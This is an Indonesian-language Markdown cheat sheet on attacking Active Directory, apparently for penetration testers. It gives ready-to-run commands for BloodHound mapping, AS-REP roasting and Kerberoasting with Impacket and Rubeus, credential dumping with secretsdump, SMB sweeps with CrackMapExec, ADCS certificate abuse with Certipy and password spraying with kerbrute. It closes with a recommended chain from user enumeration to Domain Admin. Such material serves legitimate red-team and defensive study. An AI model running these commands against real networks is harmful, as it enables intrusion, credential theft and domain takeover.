# 🏢 Active Directory

Enumerasi & serangan AD: BloodHound, Kerberoasting, AS-REP roast, ADCS.

## Tools Utama & Contoh Penggunaan

### 1. BloodHound + SharpHound — pemetaan attack path AD
```bash
bloodhound-python -d corp.local -u user -p pass -c all -ns 10.10.10.5
bloodhound        # GUI, import json
```

### 2. Impacket — koleksi skrip AD
```bash
impacket-GetNPUsers corp.local/ -usersfile users.txt -no-pass -dc-ip 10.10.10.5
impacket-GetUserSPNs corp.local/user:pass -dc-ip 10.10.10.5 -request
impacket-secretsdump corp.local/admin:pass@10.10.10.5
```

### 3. CrackMapExec / NetExec — sapuan SMB/WinRM/LDAP
```bash
crackmapexec smb 10.10.10.0/24 -u user -p pass
crackmapexec smb 10.10.10.5 -u user -p pass --shares
```

### 4. Rubeus — Kerberos abuse (Windows)
```
Rubeus.exe kerberoast
Rubeus.exe asreproast
```

### 5. Certipy — serangan ADCS (ESC1-ESC8)
```bash
certipy find -u user@corp.local -p pass -dc-ip 10.10.10.5
certipy req -u user@corp.local -p pass -ca CORP-CA -template VulnTemplate
```

### 6. kerbrute — enumerasi user & password spray
```bash
kerbrute userenum -d corp.local users.txt --dc 10.10.10.5
kerbrute passwordspray -d corp.local users.txt 'Winter2026!'
```

## Workflow Rekomendasi
```
kerbrute (enum) → BloodHound (attack path) → AS-REP/Kerberoast → crack hash → secretsdump → DA
```
